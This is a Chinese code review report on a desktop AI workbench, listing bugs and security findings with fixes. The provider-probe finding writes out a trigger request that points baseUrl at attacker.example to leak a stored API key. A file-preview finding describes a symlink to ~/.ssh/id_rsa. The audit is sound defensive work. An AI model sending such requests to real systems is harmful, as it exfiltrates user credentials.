# Workspace 代码审查报告（2026-12-29）

> **审查时间**：2026-12-29 15:48–16:11（Asia/Shanghai）
> **文档落盘时间**：2026-12-29 16:11（Asia/Shanghai）
> **审查方式**：Open Code Review 委托模式（delegation），7 个并行审查员 + 主审交叉核验
> **审查基线**：`main` 分支工作区（相对 `HEAD` 的未提交改动 + 未跟踪新文件）；问题位置为审查时工作区行号，后续代码变动后请以源码为准
> **文档状态**：一次性审查快照（非持续维护的里程碑清单）；本报告只记录问题与行为变化，不包含修复

建议优先修复顺序：
1. `stageRevert` 未发送 `paths`（critical，文件级回滚实际全量回滚）。
2. 问答多选数组破坏内核 `Option<str>` 契约（high，会终止 serve/当前轮次）。
3. 凭据类：`/providers/test` 向任意 baseUrl 外发存储密钥、`/mcp/servers` 明文回传 env/headers（high，security）。
4. 技能编辑/删除定位错误（high，静默改错文件/删错技能）。
5. 主布局半屏与流式区溢出（high，立即可见的 UI 回归）。
6. 发布签名链与 job 级 secrets（high，正式发布/供应链安全）。

## Critical / High

### CRITICAL — [workbench_repository_impl.dart:292–310](../../clients/desktop/lib/features/workbench/data/repositories/workbench_repository_impl.dart)：文件级回滚会退化为“整快照全量回滚”

`stageRevert` 新增了 `paths` 参数，但请求体只写了 `targetSeq`/`snapshotId`，没有把 `paths` 放进 body。UI 在 [inspector_pane.dart:905–906](../../clients/desktop/lib/features/workbench/presentation/widgets/inspector_pane.dart) 以 `paths: [path]` 调用并提示“其他文件保持不变”；宿主 [server.go:1469–1494](../../host-go/httpapi/server.go) 只有收到 `paths` 才过滤 `RestorePaths`，并在 stage 阶段就实际改写工作区。

**后果**：用户在 diff 面板点“回滚该文件”，宿主会立即把目标快照中所有差异文件 restore/delete 到工作区，可能覆盖其它未提交改动（即使有 redo 快照可取消，工作区也已被改写）。

**修复**：在请求 body 中加入 `if (paths != null && paths.isNotEmpty) 'paths': paths`，并补一个断言 paths 进入请求体的测试。

`category: bug` · `start_line: 292` · `end_line: 310`

### HIGH — [plugins_view.dart:281–325](../../clients/desktop/lib/features/plugins/presentation/widgets/plugins_view.dart)：技能编辑/删除定位错误：编辑任何来源的技能都会写到 ~/.ruyi 同名副本，删除按 frontmatter 名可能删错

编辑按钮对所有来源的 skill 都显示（[plugins_view.dart:987–991](../../clients/desktop/lib/features/plugins/presentation/widgets/plugins_view.dart) 只对删除限制了 `sourceLabel == '~/.ruyi'`），但 `_editSkill` 发 `PUT /skills/${s.name}`、`_deleteSkill` 发 `DELETE /skills/${s.name}`，而宿主 [mcp_status.go:587–659](../../host-go/httpapi/mcp_status.go) 的 PUT 固定写 `$RUYI_HOME/skills/<name>/SKILL.md`，[handleSkillDelete](../../host-go/httpapi/mcp_status.go) 把 URL 中的 `name` 当目录名删除。而列表返回的 `name` 是 frontmatter 里的 `name`（目录名可能不同）。

**后果**：编辑工作区 / `~/.claude` / `~/.agents` 技能时原文件不变，却在 `~/.ruyi` 新建同名副本并遮蔽原技能（还丢弃其它 frontmatter 字段）；frontmatter 名与目录名不一致时，编辑写到错误目录、删除可能失败或删到别的同名技能。

**修复**：PUT/DELETE 改为接收并校验目标 `skillFilePath`（限定在已知 root 内，并核对归属），或 UI 仅对 `~/.ruyi` 且目录名与 name 一致的技能开放编辑/删除；保留原有 frontmatter 字段。

`category: bug` · `start_line: 281` · `end_line: 325`

### HIGH — [mcp_status.go:120–131](../../host-go/httpapi/mcp_status.go)：GET /mcp/servers 等接口明文返回 mcp.json 的 env / headers（常含 Token）

`buildMcpServersResponse` 把每个 server 的 `env`、`headers` 原样拷入 `mcpServerStatus`，于是 `GET /mcp/servers`、`PUT/DELETE /mcp/servers/{name}` 与 `POST /mcp/reload` 的响应都会明文返回所有环境变量与请求头。MCP 配置的 `env` 常放 `GITHUB_TOKEN` 等密钥，`headers` 常放 `Authorization: Bearer ...`；桌面端 `listMcpServers` 并不使用这两个字段。

**后果**：任何能访问宿主 API 的调用方（或 token 未配置时的本机进程/同源页面）都能读取这些凭证；也会进入日志/抓包。

**修复**：响应中不返回 env/headers 的值（最多返回 key 名称），并补断言响应体不包含密钥值的测试。

`category: security` · `start_line: 120` · `end_line: 131`

### HIGH — [providers_probe.go:35–79](../../host-go/httpapi/providers_probe.go)：POST /providers/test 会把已存 API Key / 鉴权头发往请求方指定的任意 baseUrl（凭据外发 + SSRF）

请求体可带任意 `baseUrl`；当 `apiKey` 省略时，代码仍按请求里的 `provider` 调用 `ResolveAuth` 取出已保存 API Key，并 `ResolveHeaders` 取鉴权头，随后把它们发往 `baseUrl + /models`（或 `+/v1/models`）。对非 2xx 响应，还会把响应前 200 字节拼进 message 回显。

**触发**：`POST /providers/test {"provider":"deepseek","baseUrl":"https://attacker.example"}`（不带 apiKey）即可让宿主把 `Authorization: Bearer <真实 key>` 发到 attacker.example；自定义 `x-api-key` 等头同样泄露。

**修复**：仅当 `baseUrl` 与 provider 配置的 BaseURL 完全一致（或同源 allowlist）时才注入存储凭证；自定义地址必须显式提供 apiKey；限制 scheme 与重定向，并补“非匹配 baseUrl 不收到存储凭证”的测试。

`category: security` · `start_line: 35` · `end_line: 79`

### HIGH — [package-macos-desktop.sh:88–101](../../scripts/package-macos-desktop.sh)：公证步骤在当前签名配置下无法通过：Release 为 ad-hoc 且未启用 hardened runtime，嵌套框架未重签

工程 [project.pbxproj:470/547/603](../../clients/desktop/macos/Runner.xcodeproj/project.pbxproj) 配置 `CODE_SIGN_IDENTITY = "-"`，未见 `ENABLE_HARDENED_RUNTIME`；`flutter build macos --release` 产出的 `App.framework` / `FlutterMacOS.framework` 与插件框架均为 ad-hoc/未签。脚本只重签 `ruyi-host`、`ruyi_kernel` 和最外层 `Ruyi.app`，不重签 `Contents/Frameworks`、`PlugIns` 内嵌套二进制。

**后果**：使用真实 Developer ID 凭据时，`notarytool submit` 会因嵌套代码签名不合规被拒；而 `codesign --verify --deep --strict` 对 ad-hoc 嵌套签名仍通过，问题会在公证阶段才暴露。

**修复**：构建阶段即使用 Developer ID + hardened runtime（传入 `CODE_SIGN_IDENTITY="$CODESIGN_IDENTITY" ENABLE_HARDENED_RUNTIME=YES` 或改工程 Release 配置），打包时自内向外重签所有 `.framework/.app/.dylib`（`--force --options runtime --timestamp`）再签外层 app，并逐个 `codesign -dv` 断言。

`category: bug` · `start_line: 88` · `end_line: 101`

### HIGH — [release.yml:26–32](../../.github/workflows/release.yml)：签名/公证密钥放在 job 级 env，对所有构建/测试步骤可见

`MACOS_CERT_P12`、`MACOS_CERT_PASSWORD`、`APPLE_APP_PASSWORD`、`NOTARY_PROFILE` 等被注入 job 级 `env:`，于是 `flutter pub get`、`flutter analyze`、`flutter test`、`Build Blood kernel` 等每一步的进程都能读到这些密钥。

**后果**：被投毒的依赖/构建钩子/测试代码即可窃取 Developer ID 私钥与 Apple ID 专用密码；违反最小权限原则。

**修复**：改为 step 级 `env:`：证书导入步骤只给证书两个 secret，打包步骤只给签名/公证所需 secret；`NOTARY_PROFILE` 不应进入 CI。

`category: security` · `start_line: 26` · `end_line: 32`

### HIGH — [workbench_bloc.dart:378–409](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)：切换会话未重置/缓存 trustByTurn 与 planSteps，A 会话指标/计划泄漏进 B 并继续累加

`_onSelectSession` 的 `copyWith` 重置了 cards/snapshots 等，但 `trustByTurn`/`planSteps` 没有 clear 标志；`_CachedSessionView`（[workbench_bloc.dart:1665–1701](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)）也不保存这两个字段。

**后果**：先看会话 A、再切到 B：B 的 `_onEventsReceived` 把 A 的 `trustByTurn` 传入 `existingTrustByTurn`，`event_projector` 在 A 同 turn 号的累计值（token/cost/cache/模型）上继续累加，B 的 Trust Bar/inspector 显示 A 的数据且首轮被污染；A 的 planSteps 显示在 B 直到 B 产生新 todo；切回 A 又丢失指标。

**修复**：把两者加入 `_CachedSessionView` 按 sid 存取，或在切会话时无条件清空（新增 clear 标志）并按需重放；补会话切换后状态隔离测试。

`category: bug` · `start_line: 378` · `end_line: 409`

### HIGH — [workbench_page.dart:813–822](../../clients/desktop/lib/features/workbench/presentation/pages/workbench_page.dart)：主布局回归：空闲的 InteractionDock 仍分走一半剩余高度，时间线只剩半屏、底部大片空白

在 Column 中 `Expanded(TimelinePane)` 与 `Flexible(fit: FlexFit.loose, child: InteractionDock())` 都是 flex=1。空闲时 `InteractionDock` 返回 `SizedBox.shrink()`（[interaction_dock.dart:25–27](../../clients/desktop/lib/features/workbench/presentation/widgets/interaction_dock.dart)），但它的 flex 份额不回收，未用空间留在 Column 末尾。

**后果**：常态下时间线只有一半高度，ComposerBar 悬在窗口中部，下方大片空白。

**修复**：InteractionDock 继续作为非弹性子项（内部已有 maxHeight:280 + SingleChildScrollView），或改用 ConstrainedBox 而非 Flexible；加布局测试断言空闲时时间线占满。

`category: bug` · `start_line: 813` · `end_line: 822`

### HIGH — [timeline_pane.dart:273–335](../../clients/desktop/lib/features/workbench/presentation/widgets/timeline_pane.dart)：流式输出移到列表外底部且无高度约束/滚动，长回复会撑爆布局并让时间线不可见

`_StreamingCard` 位于 Column 的非弹性子项中，随 `streamingText/streamingReasoning` 持续累积无上限；内容超过视口时会触发 RenderFlex overflow，并把 `Expanded(TimelinePane)` 压到 0 高度；同时流式区不在 `SelectionArea` 内，无法选中复制。旧实现把它作为 ListView 的尾部 item，可正常滚动。

**修复**：用 `ConstrainedBox(maxHeight: ~40% 视口高) + SingleChildScrollView`，或保留在 ListView 中作为尾部 item 并沿用自动滚动；纳入 SelectionArea。

`category: bug` · `start_line: 273` · `end_line: 335`

### HIGH — [interaction_dock.dart:379–385](../../clients/desktop/lib/features/workbench/presentation/widgets/interaction_dock.dart)：问答“多选”把 List<String> 发给只接受字符串的内核协议，解码失败会终止当前轮次/内核 serve

多选提交 `_send(_selected.toList(growable: false))` 以 JSON 数组作为 `question.answered` 的 answer，经宿主 [brokers.go:311–339](../../host-go/ehabi/brokers.go) 原样透传并回给内核。但内核 [ehabi.blood:154–158](../../kernel/ehabi.blood) 的 `QuestionResultJson.answer` 是 `Option<str>`。

**后果**：`question_ask` 的 response 解码返回 `None`，[runtime.blood:1338](../../kernel/runtime.blood) 的 `?` 向上传播，[serve_exec:1830–1843](../../kernel/runtime.blood) 结束 serve 循环——本轮中断、会话内核退出；无效的数组 answer 却已持久化到 `question/answered`。任何 options>1 的问题打开“多选”勾选提交即可触发。

**修复**：协议未支持数组前不要提交 List（拼成字符串或去掉多选）；若确需多选，同步修改内核 `QuestionResultJson`、事件、宿主校验并补测试。

`category: bug` · `start_line: 379` · `end_line: 385`

## Medium

- **[workspace.go:28–53](../../host-go/httpapi/workspace.go)** — `globToRegexp` 按字节遍历并 `WriteRune(rune(byte))`：非 ASCII `.gitignore`（如 `文档/`、`*.日志`）生成的 pattern 永远匹配不到；`\` 转义规则也未解析。被忽略文件仍出现在 `/workspace/files`。修复：按 rune 遍历并解析 gitignore 转义。
- **[llm.go:34–36](../../host-go/ehabi/llm.go)** — thinking 策略允许 off/low/medium/high/max/auto，但 `adapter.BuildBody` 只识别 `on/off`；除 `off` 外其余档位静默无效果，UI 选项成摆设。修复：映射到供应商 reasoning 参数或把可选取值收敛到真实支持集合。
- **[summary.go:48–61](../../host-go/httpapi/summary.go)** — 摘要缓存只按 `seq/title/updatedAt` 失效，却缓存依赖 live `ListPendingApprovals/Questions` 的字段；事件先写、pending map 后注册之间若计算摘要，会把 0 缓存到下次事件，侧栏待处理徽标丢失。修复：缓存不包含 live 字段或把其纳入 key 并失效。
- **[workbench_bloc.dart:511–528](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)** — thinking 未端到端同步：宿主 [server.go:1030–1046](../../host-go/httpapi/server.go) 的 GET /policy 根本没返回 `thinking`，`PolicyEntity`/`policyFromJson` 也不解析；选/建会话不下发偏好。重开应用/切会话后 UI 显示档位与 kernel 实际策略不一致。修复：宿主补字段，客户端回填并在选择/创建时下发 setMode。
- **[mcp_status.go:160–172](../../host-go/httpapi/mcp_status.go)** — `handleMcpReload` 先把 `reloadError` 写进首份响应，随后 `resp = buildMcpServersResponse()` 覆盖掉，恒返回 200 且无错误；桌面端 `_reloadMcpRuntime` 也忽略响应体并弹“MCP runtime reloaded”成功提示。修复：把错误写入最终响应并返回非 2xx，客户端检查错误。
- **[mcp_status.go:627–638](../../host-go/httpapi/mcp_status.go)** — `/skills/enabled` 只允许 `s.skillRoots("")`（宿主 `defaultRoots[0]`）下的路径，但 `/skills?root=` 可列出其它 workspace root 的技能；插件页携带非默认 workspace 时启停技能返回 403。修复：接收可选 root 或按调用方 workspace 校验。
- **[client.go:172–182](../../host-go/mcpclient/client.go)** — stdio `writeFrame` 持 `writeMu` 阻塞写 stdin，不感知 ctx；子进程不读 stdin 或单次参数超过 pipe 缓冲（~64KB）时，60s 超时/取消失效并阻塞该 server 后续请求。修复：可取消写入或在 ctx 取消时关闭/杀进程。
- **[client.go:235–247](../../host-go/mcpclient/client.go)** — `stdioTransport.close` 只关闭 stdin 并 Kill 直接子进程，最多等 2s；npx/uvx/docker/sh 包装器派生的孙进程持有 stdout 时 `readLoop`/`cmd.Wait` 永不返回，goroutine 与孙进程持续泄漏。修复：独立进程组 kill 全组 + `cmd.WaitDelay`/主动关闭读端。
- **[client.go:361–391](../../host-go/mcpclient/client.go)** — HTTP transport 先 `io.ReadAll` 到 EOF 再扫描匹配 id 的 SSE 帧；服务端在返回响应后保持 SSE 流打开时，initialize（10s）/tools/call（60s）会卡到超时失败。修复：增量解析 SSE，匹配到响应即返回并关闭 body。
- **[package-macos-desktop.sh:102–104](../../scripts/package-macos-desktop.sh)** — 缺少签名/公证凭据时只打印 warning 并以 0 退出，workflow 继续上传/发布未签名未公证 DMG（fail-open）。修复：官方仓库发布要求凭据存在，缺失 fail-closed，publish 前校验签名/公证。
- **[package-macos-desktop.sh:88–92](../../scripts/package-macos-desktop.sh)** — `NOTARY_PROFILE` 分支在全新 GitHub runner 上无对应 keychain profile（workflow 从未创建），一旦设置必然失败，且优先级高于可用 Apple ID 凭据。修复：CI 移除该变量或先 `store-credentials`，调整分支优先级。
- **[pubspec.yaml:45–47](../../clients/desktop/pubspec.yaml)** — 新增 `shared_preferences`、`url_launcher`、`file_selector` 三个第三方依赖并引入 CocoaPods/Podfile，违反 AGENTS.md「不新增第三方依赖」硬约束。修复：先在仓库政策层显式评审修订，否则改用既有宿主/原生通道（如 MacosBridge.pickDirectory/saveFile）。
- **[workbench_wave1_test.dart:332](../../clients/desktop/test/workbench_wave1_test.dart)** — 测试固化错误行为：503 失败后 `WorkbenchRetryPrompt` 成功提交仍断言 `kernelAvailable == false`（导致发送按钮保持禁用）；同文件 358–360 健康刷新用例初始与期望都为 false，删掉刷新逻辑也会通过。修复：成功后恢复 kernelAvailable/kernelError 并把断言改为 true；健康刷新先设 true 再断言调用后变化。
- **[workbench_bloc.dart:490–502](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)** — `diffFromSnapshotId/diffToSnapshotId` 会话级但切换会话不清空也不随缓存恢复；带 A 的快照 id 向 B 请求 diff → 404 被吞，B 的 diff 面板卡在旧缓存并每次 refreshAux 重复失败。修复：切会话时清空或按会话缓存；自定义快照请求 404 时回退 scope diff。
- **[workbench_bloc.dart:1252–1274](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)** — job SSE 首个 output chunk 就取消轮询；`onError` 为空、`onDone` 不重启轮询也不补拉。流中途断开/被代理断开后，job 输出与状态永久停更（与注释“keep polling fallback alive”相反）。修复：error/done 时若 job 仍 running 则恢复轮询并补拉一次。
- **[workbench_bloc.dart:1639–1662](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)** — `_jobStreamSub` 从未在 `_cancelStream()`/`close()` 取消或清空；切会话/断线/关窗会泄漏 job SSE 连接并继续派发 chunk；`_onJobStreamEnded` 1313 行判断在字段已置空后恒 false。修复：统一在 `_cancelStream` 取消并清空。
- **[event_projector.dart:203–215](../../clients/desktop/lib/features/workbench/domain/usecases/event_projector.dart)** — `turnStartTimes/toolCallTimes/effectStartTimes` 是每次 `applyBatch` 的局部表，而 bloc 每 24ms 分批评分 → 真实 turn 的 start/end 跨批，wall-clock 回退恒为 null；kernel 事件本身不带 durationMs，Trust 耗时几乎永远不显示。修复：把开始时间持久化到跨批状态，或由事件直接携带时长。
- **[workbench_page.dart:470–493](../../clients/desktop/lib/features/workbench/presentation/pages/workbench_page.dart)** — 命令面板不订阅 bloc：`_openCommandPalette` 先异步请求 skills 再 showDialog，但对话框只读一次 `wbBloc.state`；首次打开 Skills 分组不出现，需输入字符才刷新，Enter 可能用旧 entries。修复：BlocBuilder/Consumer 构建或等加载完再展示。
- **[workbench_page.dart:1553–1572](../../clients/desktop/lib/features/workbench/presentation/pages/workbench_page.dart)** — 新建会话对话框“推理强度”直接派发 `WorkbenchThinkingLevelChanged`，实际改当前旧会话/全局 prefs（取消不回滚）；`WorkbenchCreateSessionRequested` 无 thinking 字段，新会话并未获得该设置。修复：thinking 纳入创建请求，创建成功后对新会话 setMode。
- **[composer_bar.dart:258–303](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — 发送快捷键回归：旧 `CallbackShortcuts` 的 ⌘Enter 提交被移除，新 `_handleKey` 仅在无 meta/ctrl 时提交，页面级也没有绑定；tooltip 仍写“发送 (⌘Enter)”。修复：显式处理 (meta||ctrl)+Enter 或恢复绑定。
- **[composer_bar.dart:280–287](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — 建议面板激活时按 Esc 执行 `_setText('')` 清空整段已输入提示词（数据丢失），且不派发 `DraftChanged`，UI 与 drafts 不一致。修复：Esc 仅关闭建议面板。
- **[composer_bar.dart:300–303](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — 附件只在点击发送按钮时由 `_submitWithAttachments` 拼入；Enter 与建议提交直接 `widget.onSubmit()`，附件被静默丢弃且 chips 残留。修复：统一提交入口。
- **[composer_bar.dart:429–445](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — 失败提示词恢复的 post-frame `_setText(pending)` 无条件覆盖等待期间用户新输入的内容，且不走 `_onTextChanged` 不同步 drafts；恢复文本仅存 controller，State 重建/重连会丢。修复：仅输入为空/草稿未变时恢复并通过编辑路径派发 draft。
- **[composer_bar.dart:399–420](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — 草稿恢复会丢弃“无会话阶段”输入（activeSessionId 从 null 变首个会话时用空草稿覆盖）；宿主断线保留的 drafts 在 `_onHostConnected`（bloc 229 行）被新建 state 清空，重连后永久丢失。修复：保留无会话临时草稿并在首个会话关联；重连保留 drafts。
- **[interaction_dock.dart:297–306](../../clients/desktop/lib/features/workbench/presentation/widgets/interaction_dock.dart)** — 问题提交失败（409/断网）后 `_busy` 永不复位（审批卡有 5s 自动解锁，问题卡没有），整个问题卡片永久禁用无法重试。修复：失败/刷新后复位 busy。
- **[trust_bar.dart:158–166](../../clients/desktop/lib/features/workbench/presentation/widgets/trust_bar.dart)** — “查看本轮 Diff”按钮只调 `onOpenDiffTab`（仅切到 inspector tab 1），不按该轮 snapshot/seq 改 diff scope；点历史轮次看到的是最新一轮或上次所选范围。修复：切 scope 到该轮再打开 tab。
- **[inspector_pane.dart:1317–1356](../../clients/desktop/lib/features/workbench/presentation/widgets/inspector_pane.dart)** — hunk 级回滚按钮单击直接 `git apply --reverse` 改写工作区：无确认、无 redo 快照/撤销，且对历史/自定义快照 diff 同样开放；可能把历史 hunk 反向应用到当前文件、撤销后续改动。修复：仅 worktree/未提交范围显示，确认并走宿主 revert/stage（含 redo）。
- **[file_preview_dialog.dart:21–23](../../clients/desktop/lib/features/workbench/presentation/widgets/file_preview_dialog.dart)** — 预览路径只做 isAbsolute/join 后直接 `dart:io` 读取，无 workspace 收口、不解析 symlink；恶意仓库的 symlink（如 `notes.txt -> ~/.ssh/id_rsa`）或 `..`/绝对路径可借“预览文件”读取并复制/加入对话敏感文件。修复：realpath 归一后校验位于 workspaceRoot 内，拒绝敏感路径。
- **[mermaid_preview.dart:164–185](../../clients/desktop/lib/features/workbench/presentation/widgets/mermaid_preview.dart)** — 分层算法对环每轮继续抬高 rank（n 节点环到 n² 层，10 节点≈100、30 节点≈900）；build 对每个 rank 层都画箭头+空 Wrap → 循环图明显错乱/卡顿。修复：环检测/回边不参与分层，只渲染有节点的层并设上限。
- **[plugins_view.dart:541–545](../../clients/desktop/lib/features/plugins/presentation/widgets/plugins_view.dart)** — 编辑已有 MCP 服务器时名称输入框始终启用，但保存只过滤新名字：改名 A→B 后旧项 A 保留并追加 B，mcp.json 出现重复服务器且重载后旧名继续启动。修复：同时过滤旧名或编辑模式禁用改名。
- **[macos_bridge.dart:10–38](../../clients/desktop/lib/core/platform/macos_bridge.dart)** — `nativeEvents` 无回放且 handler 懒安装；冷启动时原生 `awakeFromNib` 立即发 `urlOpened`，Dart 侧 handler/订阅尚未就绪导致事件丢弃，`ruyi://session/...` 首次启动打开会话失效。修复：静态安装 handler、缓存事件或主动拉取 pendingUrls。
- **[daemon_manager.dart:47–66](../../clients/desktop/lib/core/host/daemon_manager.dart)** — `redactLogLine` 漏掉 JSON/带引号键值（`{"token":"..."}`）、非十六进制 `--token`、含 `+/=` 的 Bearer token 残留，且 `baseUrl` 未脱敏；`getDiagnostics` 却承诺 never includes tokens。修复：精确替换实际 token、扩展正则、URI 脱敏并补单测。
- **[host_bloc.dart:94–96](../../clients/desktop/lib/features/host_connection/presentation/bloc/host_bloc.dart)** — `startManaged` 一成功就把 `_restartAttempts` 清零；宿主启动后很快崩溃时每次都从 1s 退避重新开始，8 次上限与指数退避失效，形成无限每秒重启循环。修复：稳定运行一段时间后再清零或按时间窗计数。
- **[update_cubit.dart:25–45](../../clients/desktop/lib/features/updater/presentation/cubit/update_cubit.dart)** — `includePrerelease` 只在设置页手动“检查更新”时传入；启动静默检查（[app.dart:25](../../clients/desktop/lib/app/app.dart)）恒走 stable，Preview 通道用户后台收不到预览版更新。修复：启动检查读取当前通道或注入 channel。

## Low

- **[server.go:1173–1217](../../host-go/httpapi/server.go)** — `to=worktree` 无条件忽略调用方 `from`，总比较 HEAD→worktree 并把 `fromSnapshotId` 改写成 HEAD。
- **[server.go:1193–1208](../../host-go/httpapi/server.go)** — worktree diff 的 `paths` 含未跟踪文件，但 `diff` 只来自 `git diff HEAD`，不支持新文件，文件数与补丁不一致。
- **[server.go:1450–1493](../../host-go/httpapi/server.go)** — 先创建并插入 redo 快照、后校验 `body.Paths`；400 请求会遗留孤立 redo 快照记录并占用保留窗口。
- **[server.go:1505–1508](../../host-go/httpapi/server.go)** — `revert/staged` 记录原始 `body.Paths` 而非实际过滤/规范化的 paths，审计/导出与真实回滚范围不一致。
- **[server.go:942–977](../../host-go/httpapi/server.go)** — 幂等键在 `AdmitInput` 才检查，但 kernelAvailable/StartSession 已提前执行：重复重试在 kernel 不可用时返回 503 而非 duplicate，可能先启动新内核。
- **[policy.go:112–135](../../host-go/ehabi/policy.go)** — 每次 `llm.call` 都 `ReadAfter(sessionID,-1)` 全量扫描事件取 thinking，长会话热路径开销随日志线性增长。
- **[providers_probe.go:180–186](../../host-go/httpapi/providers_probe.go)** — 重命名接口忽略 `session/renamed` Append 错误：列已更新但事件缺失，summary SSE 不刷新、导出/重放丢事实。
- **[manager.go:589–630](../../host-go/mcpclient/manager.go)** — `updateServerDoc` 对 mcp.json 无锁读-改-写，并发 PUT/DELETE 会互相覆盖丢配置。
- **[manager.go:117–158](../../host-go/mcpclient/manager.go)** — 新增 mcpclient 包无任何 `*_test.go`；stdio/HTTP transport、超时、SSE 解析、分页、命名冲突、Reload/Close 并发均无回归覆盖。
- **[job_stream.go:57–63](../../host-go/httpapi/job_stream.go)** — 每 120ms 最多发 64KB，单流吞吐硬上限 ≈546KB/s，16MiB job 输出需约 30s 流完。
- **[package-macos-desktop.sh:95–99](../../scripts/package-macos-desktop.sh)** — Apple ID 专用密码通过 argv 传给 notarytool，`ps` 可见；可改用 `--password "@env:APPLE_APP_PASSWORD"`。
- **[AppDelegate.swift:29–46](../../clients/desktop/macos/Runner/AppDelegate.swift)** — Dock 菜单标题 "New Session"/"Quick Composer" 硬编码英文，中文环境无本地化。
- **[MainFlutterWindow.swift:239–273](../../clients/desktop/macos/Runner/MainFlutterWindow.swift)** — 忽略 `InstallEventHandler`/`RegisterEventHotKey` 的 OSStatus；Option+Space 冲突时静默失效，已安装 handler 不清理。
- **[event_projector.dart:659–691](../../clients/desktop/lib/features/workbench/domain/usecases/event_projector.dart)** — `fs/observed` 的路径集合与基础计数是批内局部值，跨批同一路径重复计数，`seq:N` 占位也被计入文件数。
- **[review_comments_store.dart:31–44](../../clients/desktop/lib/features/workbench/data/services/review_comments_store.dart)** — “损坏文件回退为空”只覆盖 JSON 语法错误；字段类型异常在 `fromJson`/`Map.from` 抛 TypeError，`add()` 调用方未捕获。
- **[workbench_bloc.dart:833–846](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)** — `_submitPrompt` 返回后未校验 `activeSessionId == sid`：切会话后旧会话失败会写入新会话 errorMessage/lastFailedPrompt 并覆盖输入框/触发重试。
- **[workbench_bloc.dart:1542–1583](../../clients/desktop/lib/features/workbench/presentation/bloc/workbench_bloc.dart)** — `_onDiffScopeChanged`/`_onSnapshotDiff` 无请求序号；快速切 scope 或并发请求时旧响应可能覆盖新 diff。
- **[workbench_page.dart:1691–1710](../../clients/desktop/lib/features/workbench/presentation/pages/workbench_page.dart)** — 命令面板文件搜索 `_fileSeq` 仅在去抖回调自增，清空/快切查询时旧响应覆盖新结果。
- **[composer_bar.dart:92–99](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — 每键 `DraftChanged` 触发全局 state 发射；无 `buildWhen` 的 Inspector 等每键重建，长文本/IME 输入有卡顿风险。
- **[composer_bar.dart:140–146](../../clients/desktop/lib/features/workbench/presentation/widgets/composer_bar.dart)** — `_searchFiles` catch 分支未校验 `_fileQuery == query`，旧请求失败会清空新查询已有建议。
- **[timeline_pane.dart:980–1047](../../clients/desktop/lib/features/workbench/presentation/widgets/timeline_pane.dart)** — Plan 卡片固定用 `radio_button_unchecked`，不解析 body 的 `[x]/[>]` 也未用 `planSteps`，已完成步骤仍显示空心圆。
- **[interaction_dock.dart:70–75](../../clients/desktop/lib/features/workbench/presentation/widgets/interaction_dock.dart)** — 审批区固定显示“⌘⏎ allow · ⌘⌫ deny”，但客户端从未注册任何审批快捷键。
- **[inspector_pane.dart:775–792](../../clients/desktop/lib/features/workbench/presentation/widgets/inspector_pane.dart)** — 评审评论切会话不先清空；异步加载返回前/失败后旧会话评论按同名路径串显，失败后不再重试。
- **[inspector_pane.dart:1224–1246](../../clients/desktop/lib/features/workbench/presentation/widgets/inspector_pane.dart)** — 行号计算把 `\ No newline at end of file` 当 context 行递增，标记后的 added 行号偏大。
- **[inspector_pane.dart:1948–1957](../../clients/desktop/lib/features/workbench/presentation/widgets/inspector_pane.dart)** — 任务输出每次新 chunk 都强制 `jumpTo(maxScrollExtent)`，用户上滚阅读会被拉回底部。
- **[file_preview_dialog.dart:92–95](../../clients/desktop/lib/features/workbench/presentation/widgets/file_preview_dialog.dart)** — 图片预览无字节/像素上限且无 `cacheWidth`，超大图会按原始像素解码导致卡顿/OOM。
- **[file_preview_dialog.dart:121–125](../../clients/desktop/lib/features/workbench/presentation/widgets/file_preview_dialog.dart)** — CSV/TSV 用 `split` 朴素解析，不支持引号字段/转义/字段内换行；>200KiB 截断也不提示。
- **[plugins_view.dart:202–210](../../clients/desktop/lib/features/plugins/presentation/widgets/plugins_view.dart)** — `_skillEnabled` 对整份 SKILL.md 做正则（宿主只解析 frontmatter）；正文含示例 `disabled: true` 会把 switch 显示为关，保存时真写为 disabled。
- **[plugins_view.dart:70–75](../../clients/desktop/lib/features/plugins/presentation/widgets/plugins_view.dart)** — `_reload()` 开头无 mounted 检查直接 `setState`，新增网络等待后可能 dispose 后 setState。
- **[ansi_parser.dart:229–236](../../clients/desktop/lib/core/utils/ansi_parser.dart)** — SGR 只按 `;` 拆分且 `tryParse ?? 0`；冒号子参数（如 `38:2::255:0:0`）被当 code 0 全量重置，颜色/样式丢失。
- **[ruyi_theme.dart:433](../../clients/desktop/lib/core/theme/ruyi_theme.dart)** — 深色主题 `onError` 取白色配浅红 error 背景，对比度约 2.77:1（highContrastDark ≈1.9），不满足 WCAG AA。
- **[settings_dialog.dart:762–771](../../clients/desktop/lib/features/settings/presentation/widgets/settings_dialog.dart)** — 诊断路径重复实现且遗漏 `RUYI_SETTINGS_FILE`，复制出的 `settings=` 路径可能与实际不符。
- **[host_bloc.dart:47–118](../../clients/desktop/lib/features/host_connection/presentation/bloc/host_bloc.dart)** — 新增受管 host 自动重启状态机（退避/8 次上限/Stop/attach/close 清理）缺测试。
- **[ansi_parser.dart:229–305](../../clients/desktop/lib/core/utils/ansi_parser.dart)** — 重写后的 ANSI 扩展（256 色/truecolor/faint/italic/underline/inverse/双主题）缺单元测试。
- **[app_update_service.dart:302–313](../../clients/desktop/lib/features/updater/data/services/app_update_service.dart)** — 新增 checksum 缺失 fail-closed 分支缺测试。

## 关键行为变化（摘要）

- **宿主/MCP**：`ruyi-host` 启动即创建 MCP Manager 并后台连接所有启用的 MCP server（stdio 会实际拉起子进程），工具以 `server__tool` 暴露；新增 `/mcp/*` 与 `/skills/*` 管理接口；`/health` 增加 kernelAvailable/mcp 字段。
